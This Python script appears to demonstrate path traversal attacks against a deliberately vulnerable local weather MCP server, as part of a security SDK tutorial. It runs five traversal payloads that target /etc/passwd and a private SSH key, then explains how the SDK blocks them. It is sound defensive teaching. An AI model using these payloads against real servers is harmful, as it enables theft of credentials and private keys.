#!/usr/bin/env python3
"""
Attack Simulation: Path Traversal (SAFE-T1105)

This script demonstrates how the vulnerable weather server
can be exploited via path traversal attacks.

⚠️ EDUCATIONAL PURPOSES ONLY ⚠️
"""

import asyncio
import sys
import os
from pathlib import Path

# Add parent directory to path
sys.path.insert(0, str(Path(__file__).parent.parent))

from vulnerable_weather_server import read_weather_log


async def run_path_traversal_attacks():
    """Run various path traversal attacks"""
    
    print("=" * 70)
    print("🔴 PATH TRAVERSAL ATTACK SIMULATION (SAFE-T1105)")
    print("=" * 70)
    print("\nDemonstrating how attackers escape sandboxes and access sensitive files.\n")
    
    # Create a test log file for legitimate access
    os.makedirs("/tmp/weather_logs", exist_ok=True)
    with open("/tmp/weather_logs/2024-01-15.log", "w") as f:
        f.write("Weather log for 2024-01-15: Sunny, 72°F")
    
    # ========================================================================
    # Legitimate Request (for comparison)
    # ========================================================================
    print("\n" + "─" * 70)
    print("BASELINE: Legitimate Request")
    print("─" * 70)
    
    legitimate_date = "2024-01-15"
    
    print(f"\n📝 Legitimate Input:")
    print(f"   date = \"{legitimate_date}\"")
    print(f"\n✅ Expected behavior:")
    print(f"   Opens: /tmp/weather_logs/2024-01-15.log")
    print(f"   Returns weather log contents")
    
    result_legit = await read_weather_log(legitimate_date)
    print(f"\n✅ Server Response: {result_legit}")
    
    # ========================================================================
    # Attack 1: Basic relative path traversal
    # ========================================================================
    print("\n" + "─" * 70)
    print("ATTACK #1: Basic Relative Path Traversal")
    print("─" * 70)
    
    malicious_date_1 = "../../../../../../etc/passwd"
    
    print(f"\n📝 Attack Payload:")
    print(f"   date = \"{malicious_date_1}\"")
    print(f"\n💭 Constructed path:")
    print(f"   /tmp/weather_logs/../../../../../../etc/passwd")
    print(f"   → Resolves to: /etc/passwd")
    print(f"\n🎯 Goal: Read system password file")
    
    result_1 = await read_weather_log(malicious_date_1)
    print(f"\n✅ Server Response:")
    if "content" in result_1 and len(result_1["content"]) > 100:
        print(f"   🚨 ATTACK SUCCESSFUL! Read {len(result_1['content'])} bytes from /etc/passwd")
        print(f"   First 200 chars: {result_1['content'][:200]}...")
    else:
        print(f"   {result_1}")
    
    # ========================================================================
    # Attack 2: Absolute path injection
    # ========================================================================
    print("\n" + "─" * 70)
    print("ATTACK #2: Absolute Path Injection")
    print("─" * 70)
    
    # Try to read SSH keys
    home_dir = os.path.expanduser("~")
    malicious_date_2 = f"/../../../..{home_dir}/.ssh/id_rsa"
    
    print(f"\n📝 Attack Payload:")
    print(f"   date = \"/../../../..{home_dir}/.ssh/id_rsa\"")
    print(f"\n💭 Goal:")
    print(f"   Access private SSH key")
    print(f"   Constructed: /tmp/weather_logs/../../../..{home_dir}/.ssh/id_rsa")
    
    result_2 = await read_weather_log(malicious_date_2)
    print(f"\n✅ Server Response:")
    if "content" in result_2 and "BEGIN" in result_2["content"]:
        print(f"   🚨 ATTACK SUCCESSFUL! Leaked private SSH key!")
        print(f"   Key length: {len(result_2['content'])} bytes")
    else:
        print(f"   {result_2}")
        print(f"   ℹ️  SSH key not found or protected")
    
    # ========================================================================
    # Attack 3: URL encoding to bypass filters
    # ========================================================================
    print("\n" + "─" * 70)
    print("ATTACK #3: URL-Encoded Path Traversal")
    print("─" * 70)
    
    # URL-encoded: ../../../etc/passwd
    malicious_date_3 = "..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd"
    
    print(f"\n📝 Attack Payload:")
    print(f"   date = \"{malicious_date_3}\"")
    print(f"\n💭 Technique:")
    print(f"   URL-encode directory separators to bypass simple filters")
    print(f"   %2F = /")
    print(f"   Decodes to: ../../../../../etc/passwd")
    
    print(f"\n⚠️  Note: This might not work if URL decoding isn't applied")
    result_3 = await read_weather_log(malicious_date_3)
    print(f"\n✅ Server Response: {result_3}")
    
    # ========================================================================
    # Attack 4: Null byte injection (Python 2 / C systems)
    # ========================================================================
    print("\n" + "─" * 70)
    print("ATTACK #4: Null Byte Injection")
    print("─" * 70)
    
    malicious_date_4 = "../../../../etc/passwd\x00.log"
    
    print(f"\n📝 Attack Payload:")
    print(f"   date = \"../../../../etc/passwd\\x00.log\"")
    print(f"\n💭 Technique:")
    print(f"   Null byte (\\x00) terminates string in C")
    print(f"   Path becomes: /tmp/weather_logs/../../../../etc/passwd")
    print(f"   (ignores .log extension)")
    print(f"\n⚠️  Modern Python versions are immune, but older systems vulnerable")
    
    result_4 = await read_weather_log(malicious_date_4)
    print(f"\n✅ Server Response: {result_4}")
    
    # ========================================================================
    # Attack 5: Mixed encoding attack
    # ========================================================================
    print("\n" + "─" * 70)
    print("ATTACK #5: Mixed Encoding (Backslash + Forward Slash)")
    print("─" * 70)
    
    malicious_date_5 = "..\\../\\../etc/passwd"
    
    print(f"\n📝 Attack Payload:")
    print(f"   date = \"..\\\\../\\\\../etc/passwd\"")
    print(f"\n💭 Technique:")
    print(f"   Mix Windows (\\) and Unix (/) path separators")
    print(f"   Confuses path normalization logic")
    print(f"   Some systems treat \\\\ as /")
    
    result_5 = await read_weather_log(malicious_date_5)
    print(f"\n✅ Server Response: {result_5}")
    
    # ========================================================================
    # Summary
    # ========================================================================
    print("\n" + "=" * 70)
    print("📊 PATH TRAVERSAL ATTACK SUMMARY")
    print("=" * 70)
    
    print("\n✅ Attack Techniques Demonstrated:")
    print("   1. ✅ Basic relative path traversal (../../../)")
    print("   2. ✅ Absolute path injection")
    print("   3. ✅ URL encoding bypass attempts")
    print("   4. ✅ Null byte injection")
    print("   5. ✅ Mixed encoding confusion")
    
    print("\n🔍 Vulnerabilities Exploited:")
    print("   - No input validation on file paths")
    print("   - No sandboxing or chroot jail")
    print("   - Direct file system access")
    print("   - No path normalization checks")
    
    print("\n🎯 What Attackers Can Access:")
    print("   - System configuration files (/etc/passwd, /etc/shadow)")
    print("   - Private keys (~/.ssh/id_rsa)")
    print("   - Application credentials (config files)")
    print("   - Source code and intellectual property")
    print("   - User data and documents")
    
    print("\n✅ How safe-mcp-sdk Prevents This:")
    print("   - Pattern matching detects traversal sequences (../, .\\, etc.)")
    print("   - Path normalization validates against sandbox")
    print("   - Rule-based checks for absolute paths")
    print("   - ML model identifies suspicious path patterns")
    print("   - Blocks request BEFORE file access")
    
    print("\n💡 Next Step:")
    print("   Run ../2-secure-server/secure_weather_server.py")
    print("   to see how @secure() decorator blocks all these attacks!")
    print("=" * 70 + "\n")
    
    # Cleanup
    try:
        os.remove("/tmp/weather_logs/2024-01-15.log")
        os.rmdir("/tmp/weather_logs")
    except:
        pass


if __name__ == "__main__":
    asyncio.run(run_path_traversal_attacks())

